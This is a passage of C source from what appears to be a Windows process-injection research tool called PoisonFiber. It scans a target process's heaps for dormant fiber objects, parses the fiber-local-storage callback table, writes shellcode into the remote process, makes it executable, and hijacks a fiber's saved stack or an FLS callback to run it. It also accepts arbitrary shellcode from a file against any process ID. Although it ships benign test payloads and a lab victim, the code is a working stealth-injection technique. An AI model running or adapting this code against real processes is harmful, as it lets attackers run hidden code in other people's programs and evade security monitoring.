                               int *segment_heaps_out)
{
    PROCESS_BASIC_INFORMATION pbi;
    NTSTATUS status;
    ULONG64 peb_addr = 0;
    DWORD n_heaps = 0;
    ULONG64 heaps_ptr = 0;
    ULONG64 *heaps = NULL;
    DWORD hi;
    FIBER_CANDIDATE *list = NULL;
    int count = 0;
    int cap = 0;
    ULONG64 blocks_scanned = 0;
    int heaps_scanned = 0;
    int segment_heaps = 0;

    *out = NULL;
    if (blocks_scanned_out) *blocks_scanned_out = 0;
    if (heaps_scanned_out) *heaps_scanned_out = 0;
    if (segment_heaps_out) *segment_heaps_out = 0;

    if (!g_pNtQueryInformationProcess) {
        return 0;
    }
    ZeroMemory(&pbi, sizeof(pbi));
    status = g_pNtQueryInformationProcess(h_proc, ProcessBasicInformation,
                                          &pbi, sizeof(pbi), NULL);
    if (!NT_SUCCESS(status) || !pbi.PebBaseAddress) {
        return 0;
    }
    peb_addr = (ULONG64)(ULONG_PTR)pbi.PebBaseAddress;
    if (!read_remote_u32(h_proc, peb_addr + PEB_OFF_NUM_HEAPS, &n_heaps) ||
        !read_remote_u64(h_proc, peb_addr + PEB_OFF_PROCESS_HEAPS, &heaps_ptr)) {
        return 0;
    }
    if (n_heaps == 0 || n_heaps > 4096 || !is_canonical_user_ptr(heaps_ptr)) {
        return 0;
    }
    heaps = (ULONG64 *)calloc(n_heaps, sizeof(ULONG64));
    if (!heaps) {
        return 0;
    }
    if (!read_remote(h_proc, heaps_ptr, heaps, (SIZE_T)n_heaps * sizeof(ULONG64))) {
        free(heaps);
        return 0;
    }

    for (hi = 0; hi < n_heaps; hi++) {
        ULONG64 heap = heaps[hi];
        MEMORY_BASIC_INFORMATION mbi;
        DWORD heap_sig = 0;
        DWORD encode_mask = 0;
        BYTE encoding[16];
        ULONG64 segments[64];
        int segment_count = 0;
        ULONG64 list_head;
        ULONG64 cur;
        int seg_i;

        if (!is_canonical_user_ptr(heap)) {
            continue;
        }
        if (VirtualQueryEx(h_proc, (LPCVOID)(ULONG_PTR)heap, &mbi, sizeof(mbi)) != sizeof(mbi)) {
            continue;
        }
        if (mbi.State != MEM_COMMIT || mbi.Type != MEM_PRIVATE ||
            (mbi.Protect & 0xFF) != PAGE_READWRITE) {
            continue;
        }
        if (!read_remote_u32(h_proc, heap + 0x10, &heap_sig)) {
            continue;
        }
        if (heap_sig == SEGMENT_HEAP_SIGNATURE) {
            printf("[*] heap 0x%llx uses SegmentHeap (0x%08lx); skipping\n",
                   (unsigned long long)heap, (unsigned long)heap_sig);
            continue;
        }
        if (heap_sig != HEAP_SEG_SIGNATURE) {
            continue;
        }
        heaps_scanned++;
        segment_heaps++;

        ZeroMemory(encoding, sizeof(encoding));
        if (!read_remote_u32(h_proc, heap + HEAP_OFF_ENCODE_MASK, &encode_mask)) {
            encode_mask = 0;
        }
        if (encode_mask != 0 &&
            !read_remote(h_proc, heap + HEAP_OFF_ENCODING, encoding, sizeof(encoding))) {
            continue;
        }

        /* First segment is the _HEAP allocation base itself. */
        segments[segment_count++] = heap;

        /* Traverse _HEAP_SEGMENT.SegmentListEntry at heap + 0x18. */
        list_head = heap + 0x18;
        if (read_remote_u64(h_proc, list_head, &cur)) {
            int guard = 0;
            while (cur != 0 && cur != list_head && guard < 64 && segment_count < 64) {
                ULONG64 seg_addr;
                DWORD seg_sig = 0;
                int seen = 0;
                if (cur < 0x18) {
                    break;
                }
                seg_addr = cur - 0x18;
                for (seg_i = 0; seg_i < segment_count; seg_i++) {
                    if (segments[seg_i] == seg_addr) {
                        seen = 1;
                        break;
                    }
                }
                if (!seen && read_remote_u32(h_proc, seg_addr + 0x10, &seg_sig) &&
                    seg_sig == HEAP_SEG_SIGNATURE) {
                    segments[segment_count++] = seg_addr;
                }
                if (!read_remote_u64(h_proc, cur, &cur)) {
                    break;
                }
                guard++;
            }
        }

        for (seg_i = 0; seg_i < segment_count; seg_i++) {
            BYTE segbuf[0x58];
            ULONG64 seg_addr = segments[seg_i];
            ULONG64 seg_heap, first_entry, last_valid;
            DWORD num_pages = 0, uncommitted_pages = 0;
            ULONG64 last_committed;
            ULONG64 region_bytes;
            BYTE *buffer;
            ULONG64 off = 0;

            if (!read_remote(h_proc, seg_addr, segbuf, sizeof(segbuf))) {
                continue;
            }
            if (rd_u32(segbuf + 0x10) != HEAP_SEG_SIGNATURE) {
                continue;
            }
            seg_heap = rd_u64(segbuf + 0x28);
            first_entry = rd_u64(segbuf + 0x40);
            last_valid = rd_u64(segbuf + 0x48);
            num_pages = rd_u32(segbuf + 0x38);
            uncommitted_pages = rd_u32(segbuf + 0x50);
            (void)seg_heap;
            (void)num_pages;
            if (!first_entry || !last_valid || last_valid <= first_entry) {
                continue;
            }
            last_committed = last_valid - (ULONG64)uncommitted_pages * 0x1000ULL;
            if (last_committed <= first_entry) {
                continue;
            }
            region_bytes = last_committed - first_entry;
            if (region_bytes > MAX_HEAP_SCAN_BYTES) {
                printf("[*] heap segment 0x%llx committed scan range %llu bytes exceeds "
                       "cap (%u); skipping\n",
                       (unsigned long long)seg_addr,
                       (unsigned long long)region_bytes,
                       (unsigned)MAX_HEAP_SCAN_BYTES);
                continue;
            }
            buffer = (BYTE *)malloc((size_t)region_bytes);
            if (!buffer) {
                continue;
            }
            if (!read_remote(h_proc, first_entry, buffer, (SIZE_T)region_bytes)) {
                free(buffer);
                continue;
            }

            while (off + 0x10 <= region_bytes) {
                BYTE hdr[0x10];
                WORD raw_size;
                UCHAR unused;
                ULONG64 block_size;
                ULONG64 requested;
                ULONG64 block_addr;
                ULONG64 user_addr;

                memcpy(hdr, buffer + off, sizeof(hdr));
                if (encode_mask != 0) {
                    int j;
                    for (j = 0; j < 8; j++) {
                        hdr[8 + j] ^= encoding[8 + j];
                    }
                }
                raw_size = rd_u16(hdr + 8);
                unused = hdr[15];
                if (raw_size == 0) {
                    break;
                }
                block_size = (ULONG64)raw_size * HEAP_GRANULARITY;
                if (block_size < 0x10 || off + block_size > region_bytes) {
                    break;
                }
                requested = block_size > unused ? block_size - unused : 0;
                blocks_scanned++;
                block_addr = first_entry + off;
                user_addr = block_addr + 0x10;

                if (requested == FIBER_OBJECT_SIZE &&
                    off + 0x10 + FIBER_OBJECT_SIZE <= region_bytes) {
                    const BYTE *fiber_raw = buffer + off + 0x10;
                    if (validate_fiber_raw(user_addr, fiber_raw, base_cookie, NULL) &&
                        !is_excluded_fiber(user_addr, fiber_threads, fiber_thread_count)) {
                        add_dormant_candidate(&list, &count, &cap, user_addr, fiber_raw);
                    }
                }
                off += block_size;
            }
            free(buffer);
        }
    }

    free(heaps);
    *out = list;
    if (blocks_scanned_out) *blocks_scanned_out = blocks_scanned;
    if (heaps_scanned_out) *heaps_scanned_out = heaps_scanned;
    if (segment_heaps_out) *segment_heaps_out = segment_heaps;
    return count;
}

static BOOL fls_callback_value_valid(HANDLE h_proc, ULONG64 v)
{
    if (v == 0 || v == 0xFFFFFFFFFFFFFFFFULL) {
        return TRUE; /* free slot or NULL callback marker */
    }
    if (!is_canonical_user_ptr(v)) {
        return FALSE;
    }
    return region_is_executable(h_proc, v);
}

/* Determine whether `count` callback entries at `entry_base` with the given
 * stride look like a valid FLS callback array for this Windows build. Returns
 * a score based on how many slots contain a real non-zero value so that the
 * correct stride wins even when freed slots are represented as zero. */
static BOOL fls_stride_valid(HANDLE h_proc, ULONG64 entry_base, DWORD count,
                             ULONG64 stride, int *score_out)
{
    DWORD i;
    int score = 0;

    if (count == 0 || count > 4096) {
        return FALSE;
    }
    for (i = 0; i < count; i++) {
        ULONG64 v = 0;
        if (!read_remote_u64(h_proc, entry_base + (ULONG64)i * stride, &v)) {
            return FALSE;
        }
        if (!fls_callback_value_valid(h_proc, v)) {
            return FALSE;
        }
        if (v != 0) {
            score++;
        }
    }
    if (score_out) *score_out = score;
    return TRUE;
}

static void fls_table_free(FLS_TABLE *table)
{
    if (!table) {
        return;
    }
    free(table->entries);
    table->entries = NULL;
    table->count = 0;
    table->cap = 0;
}

static BOOL try_parse_fls_global(HANDLE h_proc, ULONG64 global_addr, FLS_TABLE *out)
{
    DWORD high_index = 0;
    ULONG64 chunks[8];
    int chunk_i;
    ULONG64 preferred_stride;
    FLS_TABLE table;
    int parsed_chunks = 0;

    ZeroMemory(&table, sizeof(table));
    table.global_addr = global_addr;

    if (!read_remote_u32(h_proc, global_addr + 0x50, &high_index) ||
        high_index > 4096) {
        return FALSE;
    }
    if (!read_remote(h_proc, global_addr, chunks, sizeof(chunks))) {
        return FALSE;
    }

    preferred_stride = (g_windows_build >= 22000) ? 0x18ULL : 0x10ULL;

    for (chunk_i = 0; chunk_i < 8; chunk_i++) {
        ULONG64 chunk = chunks[chunk_i];
        DWORD count = 0;
        DWORD capacity = 0x10u << chunk_i;
        ULONG64 stride = 0;
        DWORD slot;
        ULONG64 entry_base;
        DWORD base_index;

        if (chunk == 0) {
            continue;
        }
        if (!is_canonical_user_ptr(chunk)) {
            fls_table_free(&table);
            return FALSE;
        }
        if (!read_remote_u32(h_proc, chunk, &count)) {
            fls_table_free(&table);
            return FALSE;
        }
        if (count == 0 || count > capacity) {
            fls_table_free(&table);
            return FALSE;
        }
        entry_base = chunk + 0x10;
        {
            ULONG64 alt_stride = (preferred_stride == 0x18ULL) ? 0x10ULL : 0x18ULL;
            int pref_score = -1;
            int alt_score = -1;
            BOOL pref_ok = fls_stride_valid(h_proc, entry_base, count,
                                            preferred_stride, &pref_score);
            BOOL alt_ok = fls_stride_valid(h_proc, entry_base, count,
                                           alt_stride, &alt_score);
            if (pref_ok && (!alt_ok || pref_score >= alt_score)) {
                stride = preferred_stride;
            } else if (alt_ok) {
                stride = alt_stride;
            } else {
                fls_table_free(&table);
                return FALSE;
            }
        }
        table.stride = stride;
        base_index = 0x10u * ((1u << chunk_i) - 1u);
        for (slot = 0; slot < count; slot++) {
            ULONG64 entry_addr = entry_base + (ULONG64)slot * stride;
            ULONG64 callback = 0;
            DWORD index = base_index + slot;
            if (index >= MAX_FLS_ENTRIES) {
                break;
            }
            if (!read_remote_u64(h_proc, entry_addr, &callback)) {
                fls_table_free(&table);
                return FALSE;
            }
            if (table.count == table.cap) {
                int new_cap = table.cap ? table.cap * 2 : 16;
                FLS_CALLBACK_ENTRY *new_entries = (FLS_CALLBACK_ENTRY *)realloc(
                    table.entries, (size_t)new_cap * sizeof(*table.entries));
                if (!new_entries) {
                    fls_table_free(&table);
                    return FALSE;
                }
                table.entries = new_entries;
                table.cap = new_cap;
            }
            ZeroMemory(&table.entries[table.count], sizeof(table.entries[table.count]));
            table.entries[table.count].index = index;
            table.entries[table.count].chunk_index = (DWORD)chunk_i;
            table.entries[table.count].slot = slot;
            table.entries[table.count].entry_addr = entry_addr;
            table.entries[table.count].callback = callback;
            table.count++;
        }
        parsed_chunks++;
    }

    if (parsed_chunks == 0 || table.count == 0) {
        fls_table_free(&table);
        return FALSE;
    }
    *out = table;
    return TRUE;
}

static BOOL find_fls_table_from_data(HANDLE h_proc, ULONG64 fls_data,
                                     FLS_TABLE *out)
{
    ULONG64 nodes[MAX_FLS_LIST_NODES];
    int node_count = 0;
    ULONG64 cur = fls_data;
    int guard = 0;
    int i;

    if (!is_canonical_user_ptr(fls_data)) {
        return FALSE;
    }
    while (cur != 0 && guard < MAX_FLS_LIST_NODES) {
        ULONG64 next = 0;
        int seen = 0;
        for (i = 0; i < node_count; i++) {
            if (nodes[i] == cur) {
                seen = 1;
                break;
            }
        }
        if (seen) {
            break;
        }
        nodes[node_count++] = cur;
        if (!read_remote_u64(h_proc, cur, &next)) {
            break;
        }
        cur = next;
        guard++;
    }

    for (i = 0; i < node_count; i++) {
        ULONG64 candidate_global;
        if (nodes[i] < 0x40) {
            continue;
        }
        candidate_global = nodes[i] - 0x40;
        if (!is_canonical_user_ptr(candidate_global)) {
            continue;
        }
        if (try_parse_fls_global(h_proc, candidate_global, out)) {
            return TRUE;
        }
    }
    return FALSE;
}

static void print_fls_entries(const FLS_TABLE *table, const FLS_CALLBACK_ENTRY *selected)
{
    int i;
    int printed = 0;
    printf("[*] FLS callback table at 0x%llx: %d slot(s), entry stride 0x%llx\n",
           (unsigned long long)table->global_addr, table->count,
           (unsigned long long)table->stride);
    for (i = 0; i < table->count; i++) {
        const FLS_CALLBACK_ENTRY *e = &table->entries[i];
        if (e->callback == 0xFFFFFFFFFFFFFFFFULL) {
            continue;
        }
        if (printed < 24 || (selected && e->index == selected->index)) {
            printf("[*]   FLS index %lu callback=0x%llx%s\n",
                   (unsigned long)e->index,
                   (unsigned long long)e->callback,
                   (selected && e->index == selected->index) ? " (selected)" : "");
            printed++;
        }
    }
}

static const FLS_CALLBACK_ENTRY *select_fls_entry(const FLS_TABLE *table,
                                                   int forced_index,
                                                   ULONG64 main_base,
                                                   ULONG64 main_size)
{
    int i;
    const FLS_CALLBACK_ENTRY *best = NULL;

    if (forced_index >= 0) {
        for (i = 0; i < table->count; i++) {
            if (table->entries[i].index == (DWORD)forced_index) {
                return &table->entries[i];
            }
        }
        return NULL;
    }

    if (main_base != 0 && main_size != 0) {
        for (i = 0; i < table->count; i++) {
            const FLS_CALLBACK_ENTRY *e = &table->entries[i];
            if (e->callback == 0xFFFFFFFFFFFFFFFFULL) {
                continue;
            }
            if (e->callback >= main_base && e->callback < main_base + main_size) {
                if (!best || e->index > best->index) {
                    best = e;
                }
            }
        }
        if (best) {
            return best;
        }
    }

    /* Fallback: choose the highest-index non-NULL callback. User callbacks are
     * normally allocated after the CRT/system slots. */
    for (i = 0; i < table->count; i++) {
        const FLS_CALLBACK_ENTRY *e = &table->entries[i];
        if (e->callback == 0xFFFFFFFFFFFFFFFFULL || e->callback == 0) {
            continue;
        }
        if (!best || e->index > best->index) {
            best = e;
        }
    }
    return best;
}

static BOOL get_main_module_range(DWORD pid, ULONG64 *base_out, ULONG64 *size_out)
{
    HANDLE snap;
    MODULEENTRY32W me;
    BOOL more;
    BOOL found = FALSE;

    *base_out = 0;
    *size_out = 0;
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) {
        return FALSE;
    }
    ZeroMemory(&me, sizeof(me));
    me.dwSize = sizeof(me);
    more = Module32FirstW(snap, &me);
    while (more) {
        if (me.th32ProcessID == pid) {
            *base_out = (ULONG64)(ULONG_PTR)me.modBaseAddr;
            *size_out = (ULONG64)me.modBaseSize;
            found = TRUE;
            break;
        }
        more = Module32NextW(snap, &me);
    }
    CloseHandle(snap);
    return found;
}

static BOOL stage_payload(HANDLE h_proc, const BYTE *sc, DWORD sc_size,
                          LPVOID *exec_out, SIZE_T *exec_size_out,
                          LPVOID *marker_out,
                          ULONG64 *stub_out, ULONG64 *shell_out, ULONG64 *marker_addr_out,
                          size_t *stub_len_out)
{
    SIZE_T exec_size;
    LPVOID exec_buf = NULL;
    LPVOID marker_buf = NULL;
    ULONG64 stub_addr;
    ULONG64 shell_addr;
    ULONG64 marker_addr;
    BYTE stub[128];
    size_t stub_len;
    BYTE *page = NULL;
    SIZE_T written = 0;
    DWORD old_protect = 0;
    DWORD zero = 0;

    *exec_out = NULL;
    *marker_out = NULL;
    if (sc_size == 0) {
        fprintf(stderr, "[-] empty payload\n");
        return FALSE;
    }
    exec_size = (SIZE_T)align_up_u64((ULONGLONG)SHELL_OFFSET + sc_size, 0x1000);
    exec_buf = VirtualAllocEx(h_proc, NULL, exec_size,
                              MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!exec_buf) {
        fprintf(stderr, "[-] VirtualAllocEx(exec staging %lu bytes) failed (error %lu)\n",
                (unsigned long)exec_size, GetLastError());
        return FALSE;
    }
    marker_buf = VirtualAllocEx(h_proc, NULL, 0x1000,
                                MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!marker_buf) {
        fprintf(stderr, "[-] VirtualAllocEx(marker) failed (error %lu)\n", GetLastError());
        VirtualFreeEx(h_proc, exec_buf, 0, MEM_RELEASE);
        return FALSE;
    }
    stub_addr = (ULONG64)(ULONG_PTR)exec_buf;
    shell_addr = stub_addr + SHELL_OFFSET;
    marker_addr = (ULONG64)(ULONG_PTR)marker_buf;

    stub_len = build_wrapper_stub(stub, shell_addr, marker_addr);
    if (stub_len > SHELL_OFFSET) {
        fprintf(stderr, "[-] internal error: wrapper stub too large (%lu bytes)\n",
                (unsigned long)stub_len);
        VirtualFreeEx(h_proc, exec_buf, 0, MEM_RELEASE);
        VirtualFreeEx(h_proc, marker_buf, 0, MEM_RELEASE);
        return FALSE;
    }

    page = (BYTE *)calloc(1, exec_size);
    if (!page) {
        fprintf(stderr, "[-] out of memory staging payload\n");
        VirtualFreeEx(h_proc, exec_buf, 0, MEM_RELEASE);
        VirtualFreeEx(h_proc, marker_buf, 0, MEM_RELEASE);
        return FALSE;
    }
    memcpy(page, stub, stub_len);
    memcpy(page + SHELL_OFFSET, sc, sc_size);
    if (!WriteProcessMemory(h_proc, exec_buf, page, exec_size, &written) ||
        written != exec_size) {
        fprintf(stderr, "[-] WriteProcessMemory(stub+shellcode) failed "
                        "(error %lu, %lu/%lu)\n", GetLastError(),
                (unsigned long)written, (unsigned long)exec_size);
        free(page);
        VirtualFreeEx(h_proc, exec_buf, 0, MEM_RELEASE);
        VirtualFreeEx(h_proc, marker_buf, 0, MEM_RELEASE);
        return FALSE;
    }
    free(page);
    if (!WriteProcessMemory(h_proc, marker_buf, &zero, sizeof(zero), &written)) {
        fprintf(stderr, "[-] WriteProcessMemory(marker) failed (error %lu)\n", GetLastError());
        VirtualFreeEx(h_proc, exec_buf, 0, MEM_RELEASE);
        VirtualFreeEx(h_proc, marker_buf, 0, MEM_RELEASE);
        return FALSE;
    }
    if (!VirtualProtectEx(h_proc, exec_buf, exec_size,
                          PAGE_EXECUTE_READ, &old_protect)) {
        fprintf(stderr, "[-] VirtualProtectEx(stub+shellcode RW->RX) failed (error %lu)\n",
                GetLastError());
        VirtualFreeEx(h_proc, exec_buf, 0, MEM_RELEASE);
        VirtualFreeEx(h_proc, marker_buf, 0, MEM_RELEASE);
        return FALSE;
    }

    *exec_out = exec_buf;
    *exec_size_out = exec_size;
    *marker_out = marker_buf;
    *stub_out = stub_addr;
    *shell_out = shell_addr;
    *marker_addr_out = marker_addr;
    if (stub_len_out) *stub_len_out = stub_len;
    printf("[+] staged wrapper stub at 0x%llx (%lu bytes), shellcode at 0x%llx "
           "(%lu bytes), marker at 0x%llx (exec page RX)\n",
           (unsigned long long)stub_addr, (unsigned long)stub_len,
           (unsigned long long)shell_addr, (unsigned long)sc_size,
           (unsigned long long)marker_addr);
    return TRUE;
}

static BOOL wait_for_marker_or_exit(HANDLE h_proc, ULONG64 marker_addr,
                                    DWORD timeout_ms, int *process_exited_out,
                                    DWORD *process_code_out)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;

    for (;;) {
        DWORD marker = 0;
        if (read_remote_u32(h_proc, marker_addr, &marker) &&
            marker == COMPLETION_MARKER) {
            return TRUE;
        }
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            *process_exited_out = 1;
            GetExitCodeProcess(h_proc, process_code_out);
            return FALSE;
        }
        if (GetTickCount64() >= deadline) {
            return FALSE;
        }
        Sleep(10);
    }
}

static BOOL check_payload_side_effect(const char *result_check, DWORD target_pid,
                                      DWORD timeout_ms, int spawned)
{
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR path[MAX_PATH + 64];
        char path_ascii[MAX_PATH + 128];
        if (!wait_for_temp_file(target_pid, timeout_ms) ||
            !build_temp_file_path(path, sizeof(path) / sizeof(path[0]), target_pid)) {
            fprintf(stderr, "[-] expected temp file not found for pid %lu\n",
                    (unsigned long)target_pid);
            return FALSE;
        }
        WideCharToMultiByte(CP_ACP, 0, path, -1, path_ascii,
                            (int)sizeof(path_ascii), NULL, NULL);
        printf("[+] verified temp file created: %s\n", path_ascii);
    } else if (result_check && strcmp(result_check, "print_message") == 0) {
        if (spawned) {
            printf("[+] verified payload execution; print_message output should appear "
                   "on target stdout (MutaGen-ICE)\n");
        } else {
            printf("[*] print_message ran, but existing --pid stdout is not captured; "
                   "use create_temp_file to verify an existing target\n");
        }
    } else if (result_check && strcmp(result_check, "exit_error") == 0) {
        /* callers verify exit code via WaitForSingleObject path */
    } else if (!result_check && !spawned) {
        printf("[*] raw shellcode delivery is not remotely verifiable on an existing "
               "--pid target\n");
    }
    return TRUE;
}

static BOOL validate_redirect_target(HANDLE h_proc, const FIBER_CANDIDATE *cand,
                                     ULONG64 *rsp_out, ULONG64 *continuation_out)
{
    ULONG64 rsp = rd_u64(cand->raw + FIBER_OFF_CONTEXT_RSP);
    ULONG64 rip = rd_u64(cand->raw + FIBER_OFF_CONTEXT_RIP);
    ULONG64 stack_limit = rd_u64(cand->raw + FIBER_OFF_STACK_LIMIT);
    ULONG64 stack_base = rd_u64(cand->raw + FIBER_OFF_STACK_BASE);
    ULONG64 cont = 0;

    if (!is_canonical_user_ptr(rsp) || rsp <= stack_limit || rsp > stack_base) {
        return FALSE;
    }
    if (rsp < stack_limit + 0x40) {
        return FALSE;
    }
    if (!read_remote_u64(h_proc, rsp, &cont) || !is_canonical_user_ptr(cont)) {
        return FALSE;
    }
    if (!region_is_executable(h_proc, cont)) {
        return FALSE;
    }
    /* For a fiber saved in SwitchToFiber, Rip is the continuation address
     * popped from [Rsp]. For a never-scheduled fiber Rip is zero and [Rsp]
     * points at RtlUserFiberStart/RtlUserThreadStart. */
    if (rip != 0 && rip != cont) {
        return FALSE;
    }
    if (!region_is_writable(h_proc, rsp - 8)) {
        return FALSE;
    }
    *rsp_out = rsp;
    *continuation_out = cont;
    return TRUE;
}

static const FIBER_CANDIDATE *choose_dormant_fiber(HANDLE h_proc,
                                                    const FIBER_CANDIDATE *candidates,
                                                    int candidate_count,
                                                    ULONG64 forced_addr)
{
    int i;
    const FIBER_CANDIDATE *best = NULL;
    int best_score = -1;

    if (candidate_count <= 0) {
        return NULL;
    }
    for (i = 0; i < candidate_count; i++) {
        const FIBER_CANDIDATE *c = &candidates[i];
        ULONG64 rsp = 0, cont = 0;
        ULONG64 rip;
        int score = 0;
        if (forced_addr != 0 && c->addr != forced_addr) {
            continue;
        }
        if (!validate_redirect_target(h_proc, c, &rsp, &cont)) {
            if (forced_addr == 0) {
                printf("[*] dormant fiber 0x%llx failed resume validation; skipping\n",
                       (unsigned long long)c->addr);
            }
            continue;
        }
        rip = rd_u64(c->raw + FIBER_OFF_CONTEXT_RIP);
        if (rip == 0) {
            score = 2; /* never-scheduled fiber */
        } else {
            BYTE insn[5];
            ZeroMemory(insn, sizeof(insn));
            if (read_remote(h_proc, cont, insn, sizeof(insn)) &&
                insn[0] == 0x48 && insn[1] == 0x83 && insn[2] == 0xC4 &&
                insn[3] == 0x28 && insn[4] == 0xC3) {
                score = 3; /* saved inside SwitchToFiber (add rsp,28h; ret) */
            } else {
                score = 1;
            }
        }
        if (score > best_score) {
            best_score = score;
            best = c;
        }
    }
    return best;
}

int main(int argc, char **argv)
{
    DWORD target_pid = 0;
    DWORD target_tid = 0;
    DWORD victim_wait = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    int keep_victim = 0;
    int victim_mode_arg = 0;
    VictimMode victim_mode = VICTIM_MODE_FIBER;
    InjectMode inject_mode = INJECT_MODE_REDIRECT;
    int fls_index_opt = -1;
    ULONG64 forced_fiber_addr = 0;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;

    HANDLE h_proc = NULL;
    int fiber_thread_count = 0;
    FIBER_THREAD_INFO *fiber_threads = NULL;
    int selected_fiber_thread = -1;
    FIBER_CANDIDATE *dormant = NULL;
    int dormant_count = 0;
    ULONG64 blocks_scanned = 0;
    int heaps_scanned = 0;
    int segment_heaps = 0;

    LPVOID exec_buf = NULL;
    SIZE_T exec_size = 0;
    LPVOID marker_buf = NULL;
    ULONG64 stub_addr = 0;
    ULONG64 shell_addr = 0;
    ULONG64 marker_addr = 0;
    size_t stub_len = 0;

    int marker_seen = 0;
    int process_exited = 0;
    DWORD process_code = 0;
    DWORD wait_res = 0;
    int rc = 1;
    int i;

    /* Mode-specific state. */
    ULONG64 chosen_fiber_addr = 0;
    ULONG64 orig_ctx_rsp = 0;
    ULONG64 new_ctx_rsp = 0;
    ULONG64 new_rsp_backup = 0;
    int redirect_applied = 0;
    int redirect_restored = 0;
    ULONG64 fls_entry_addr = 0;
    ULONG64 fls_orig_callback = 0;
    DWORD fls_selected_index = 0;
    int fls_applied = 0;
    int fls_restored = 0;

    ZeroMemory(&pi, sizeof(pi));

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode_arg = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--victim-mode") == 0 && i + 1 < argc) {
            const char *m = argv[++i];
            if (strcmp(m, "fiber") != 0) {
                fprintf(stderr, "[-] unknown victim mode '%s' (try fiber)\n", m);
                return 2;
            }
            victim_mode = VICTIM_MODE_FIBER;
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--thread-id") == 0 && i + 1 < argc) {
            target_tid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--mode") == 0 && i + 1 < argc) {
            const char *m = argv[++i];
            if (strcmp(m, "redirect") == 0 || strcmp(m, "dr") == 0) {
                inject_mode = INJECT_MODE_REDIRECT;
            } else if (strcmp(m, "fls") == 0 || strcmp(m, "fls-user") == 0 ||
                       strcmp(m, "cu") == 0) {
                inject_mode = INJECT_MODE_FLS;
            } else {
                fprintf(stderr, "[-] unknown mode '%s' (try redirect or fls)\n", m);
                return 2;
            }
        } else if (strcmp(argv[i], "--fls-index") == 0 && i + 1 < argc) {
            fls_index_opt = (int)strtol(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--fiber-address") == 0 && i + 1 < argc) {
            forced_fiber_addr = (ULONG64)strtoull(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    load_dynamic_apis();

    if (victim_mode_arg) {
        return run_victim(victim_wait, victim_mode);
    }

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] Technique 11: PoisonFiber (remote fiber injection)\n");
    printf("[*] Windows build=%lu, FLS callback stride assumed=%s\n",
           (unsigned long)g_windows_build,
           g_windows_build >= 22000 ? "0x18 (Win11+)" : "0x10 (pre-Win11)");
    printf("[*] required precondition: target thread has HasFiberData set and uses "
           "fibers; redirect mode requires a dormant fiber that the target switches "
           "to, fls mode requires FLS data/callback table and a callback trigger "
           "(no CreateRemoteThread, suspension, context-set, or APC)\n");

    if (!g_pNtQueryInformationThread || !g_pNtQueryInformationProcess) {
        fprintf(stderr, "[-] required ntdll APIs unavailable "
                        "(NtQueryInformationThread/NtQueryInformationProcess)\n");
        return 1;
    }

    /* Resolve payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' (try print_message, "
                            "create_temp_file, exit_error)\n", payload_name);
            return 2;
        }
    }
    printf("[+] payload: %s (%lu bytes), injection mode: %s\n", sc_source,
           (unsigned long)sc_size,
           inject_mode == INJECT_MODE_REDIRECT ? "redirect (dormant fiber)" : "fls (callback)");

    if (target_pid != 0 && result_check && strcmp(result_check, "exit_error") == 0) {
        fprintf(stderr, "[-] refusing to inject exit_error into existing --pid %lu; "
                        "exit_error is only allowed on a self-spawned victim\n",
                (unsigned long)target_pid);
        if (sc_owned) {
            free((void *)sc);
        }
        return 2;
    }

    /* Obtain target PID (spawn benign fiber victim by default). */
    if (target_pid == 0) {
        if (!spawn_victim(victim_wait, victim_mode, &pi)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu tid=%lu mode=%ls\n",
               (unsigned long)target_pid, (unsigned long)pi.dwThreadId,
               victim_mode_name(victim_mode));
        printf("[*] lab victim precondition: --victim-mode fiber converts the main "
               "thread to a fiber, creates a secondary fiber and a user FLS callback "
